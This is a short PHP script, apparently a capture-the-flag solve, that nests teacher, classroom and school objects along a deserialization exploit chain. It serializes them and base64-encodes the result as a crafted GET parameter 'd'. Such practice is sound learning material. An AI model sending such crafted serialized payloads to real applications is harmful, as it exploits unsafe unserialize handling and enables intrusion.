<?php
class teacher{
    public $name;
    public $rank;
    private $salary;
    public function __construct($name,$rank,$salary = 10000){
        $this->name = $name;
        $this->rank = $rank;
        $this->salary = $salary;
    }
}

class classroom{
    public $name;
    public $leader;
    public function __construct($name,$leader){
        $this->name = $name;
        $this->leader = $leader;
    }
}

class school{
    public $department;
    public $headmaster;
    public function __construct($department,$headmaster){
        $this->department = $department;
        $this->headmaster = $headmaster;
    }
}

// 按利用链构造对象
$t = new teacher('ing', 'department');          // leader 的条件
$c = new classroom('one class', $t);            // 班级的条件
$s = new school($c, 'ong');                     // headmaster = 'ong'

$payload = serialize($s);
echo "序列化结果：\n" . $payload . "\n\n";
echo "Base64 编码（GET 参数 d 的值）：\n" . base64_encode($payload) . "\n";
